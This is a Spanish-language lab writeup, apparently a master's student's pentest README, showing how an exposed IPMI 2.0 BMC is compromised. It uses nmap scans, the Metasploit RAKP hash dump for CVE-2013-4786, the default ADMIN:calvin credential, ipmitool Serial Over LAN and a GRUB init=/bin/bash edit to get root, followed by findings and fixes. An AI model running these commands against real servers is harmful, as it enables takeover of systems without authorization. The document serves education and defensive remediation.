<div align="center">

# 🔓 CTG — IPMI expuesto

### De un BMC con IPMI 2.0 vulnerable a `root` en el sistema operativo

**Writeup de pentesting · Máster en Ciberseguridad**

![IPMI](https://img.shields.io/badge/IPMI-2.0-c0392b?style=for-the-badge)
![CVE](https://img.shields.io/badge/CVE--2013--4786-RAKP_hash-b7472a?style=for-the-badge)
![Kali](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Metasploit](https://img.shields.io/badge/Metasploit-2596CD?style=for-the-badge&logo=metasploit&logoColor=white)

![Dificultad](https://img.shields.io/badge/resultado-root-2ea043?style=flat-square)
![Tipo](https://img.shields.io/badge/vector-out--of--band_(BMC)-8250df?style=flat-square)

📄 **[Writeup completo en PDF](Writeup-CTG-IPMI-Julio_Valcarcel.pdf)** · 🖼️ **[Capturas](capturas/)**

</div>

---

## 🎯 Resumen

El objetivo expone un **controlador de gestión de placa base (BMC)** con **IPMI 2.0**, un protocolo de administración fuera de banda. Aprovechando dos debilidades propias de IPMI —el *cipher zero* y la entrega del hash RAKP (**CVE-2013-4786**)— se obtienen credenciales de administrador del BMC. Con ellas se abre una **consola serie (Serial Over LAN)**, se reinicia el equipo y se interrumpe **GRUB** para arrancar con `init=/bin/bash`, logrando una shell de **root** sin contraseña.

| | |
|:--|:--|
| 🎯 **Objetivo** | `10.206.11.3` · servidor CTG (VM QEMU) |
| 💻 **Máquina atacante** | Kali Linux · `10.206.11.2` (acceso vía MobaXterm) |
| 🏁 **Resultado** | Compromiso total — acceso `root` |

## ⛓️ Cadena de ataque

```mermaid
flowchart LR
    R["🔍 Recon<br/>nmap TCP/UDP"] --> I["📡 IPMI 623/udp<br/>cipher-zero"]
    I --> H["🔑 Hash RAKP<br/>CVE-2013-4786"]
    H --> C["👤 ADMIN:calvin<br/>credencial por defecto"]
    C --> S["🖥️ Serial Over LAN<br/>consola serie"]
    S --> G["⚙️ GRUB<br/>init=/bin/bash"]
    G --> ROOT["🏴 root"]
```

## 🛠️ Fases

<details open>
<summary><b>1 · Reconocimiento</b></summary>

<br>

```bash
# escaneo completo de puertos TCP
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.206.11.3 -oN nmap-tcp.txt
# IPMI va por UDP y el escaneo TCP no lo ve
nmap -sCV -p80 10.206.11.3
sudo nmap -sU -p623 10.206.11.3
```

Solo hay **80/tcp** (un `SimpleHTTPServer` de Python cuyo título ya adelanta el vector) y, en UDP, **623/udp** (`asf-rmcp`): IPMI.

<p align="center"><img src="capturas/03_servicio_web_ipmi_623udp.png" width="80%"></p>

</details>

<details>
<summary><b>2 · Enumeración de IPMI (cipher zero)</b></summary>

<br>

```bash
sudo nmap -sU -p623 --script ipmi-version,ipmi-cipher-zero 10.206.11.3
```

El BMC ejecuta **IPMI 2.0** y es **VULNERABLE** a *RAKP Cipher Zero Authentication Bypass*: acepta la suite de cifrado «0», que permite autenticarse con cualquier contraseña contra una cuenta válida.

<p align="center"><img src="capturas/04_ipmi_cipher_zero_vulnerable.png" width="80%"></p>

</details>

<details>
<summary><b>3 · Extracción de credenciales — CVE-2013-4786</b></summary>

<br>

Por diseño, un IPMI 2.0 entrega el hash HMAC-SHA1 (RAKP) de cualquier usuario válido **antes** de completar la autenticación. Se vuelca con Metasploit:

```bash
msfconsole -q
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS 10.206.11.3
run
```

El módulo vuelca el hash de **ADMIN** y lo rompe con su diccionario: la contraseña es **`calvin`** (clave de fábrica de los BMC/iDRAC de Dell).

<p align="center"><img src="capturas/05_hash_rakp_admin_calvin.png" width="80%"></p>

</details>

<details>
<summary><b>4 · Acceso al BMC</b></summary>

<br>

```bash
ipmitool -I lanplus -H 10.206.11.3 -U ADMIN -P calvin chassis status
```

El BMC responde `System Power: on`: control total del controlador de gestión, incluido el encendido/apagado y la consola serie.

</details>

<details>
<summary><b>5 · Consola serie (Serial Over LAN)</b></summary>

<br>

```bash
ipmitool -I lanplus -H 10.206.11.3 -U ADMIN -P calvin sol info
ipmitool -I lanplus -H 10.206.11.3 -U ADMIN -P calvin sol activate
```

La SOL aparece como `Enabled: true`. Con la consola abierta se ve en directo el arranque del sistema operativo.

</details>

<details>
<summary><b>6 · Escalada a root vía GRUB</b></summary>

<br>

Con la consola SOL abierta, desde otra terminal se reinicia el equipo por el BMC:

```bash
ipmitool -I lanplus -H 10.206.11.3 -U ADMIN -P calvin chassis power reset
```

En la consola aparece el menú de GRUB. Se edita la entrada y se añade `init=/bin/bash` a la línea del kernel:

```text
linux /vmlinuz-6.1-ctg root=/dev/vda1 rw quiet init=/bin/bash
```

Al arrancar, el sistema entra directamente en una shell de **root** sin pedir contraseña.

<p align="center"><img src="capturas/09_shell_root.png" width="80%"></p>

</details>

## 🔥 Hallazgos

| # | Hallazgo | Severidad | Detalle |
|:-:|:--|:--|:--|
| 1 | IPMI accesible por red | 🟠 Alta | BMC con `623/udp` expuesto en el segmento |
| 2 | Cipher Zero Authentication Bypass | 🔴 Crítica | IPMI 2.0 acepta cipher 0 (sin contraseña efectiva) |
| 3 | Volcado de hash RAKP (CVE-2013-4786) | 🔴 Crítica | Hash de ADMIN obtenible sin autenticar |
| 4 | Credencial por defecto | 🔴 Crítica | `ADMIN:calvin` (clave de fábrica) |
| 5 | Control físico vía BMC | 🟠 Alta | Reinicio y consola serie del equipo |
| 6 | Arranque sin protección | 🟠 Alta | GRUB editable → `init=/bin/bash` → root |

## 🛡️ Recomendaciones

- **Segmentar la red de gestión**: el IPMI/BMC nunca debe ser accesible desde redes de uso general.
- **Deshabilitar cipher 0** en el BMC y aplicar el firmware que mitiga CVE-2013-4786.
- **Cambiar las credenciales por defecto** (`ADMIN:calvin`) por unas robustas y únicas.
- **Proteger GRUB con contraseña** para impedir editar los parámetros de arranque, y cifrar el disco si el modelo de amenaza lo exige.

## 📂 Estructura

```text
📦 writeup-ctg
 ┣ 📄 Writeup-CTG-IPMI-Julio_Valcarcel.pdf   Writeup completo con capturas
 ┗ 🖼️ capturas/   Las 10 figuras del writeup, de recon a root
```

---

> [!WARNING]
> **Aviso de autorización.** Prueba de intrusión realizada con fines **educativos** sobre un entorno de laboratorio controlado y autorizado. Las técnicas descritas solo deben emplearse sobre sistemas para los que se dispone de **permiso explícito**.

<div align="center">

**Julio Valcárcel** · Estudiante del máster en Ciberseguridad

[![GitHub](https://img.shields.io/badge/GitHub-juliovalcarceee-181717?style=flat-square&logo=github)](https://github.com/juliovalcarceee)

</div>
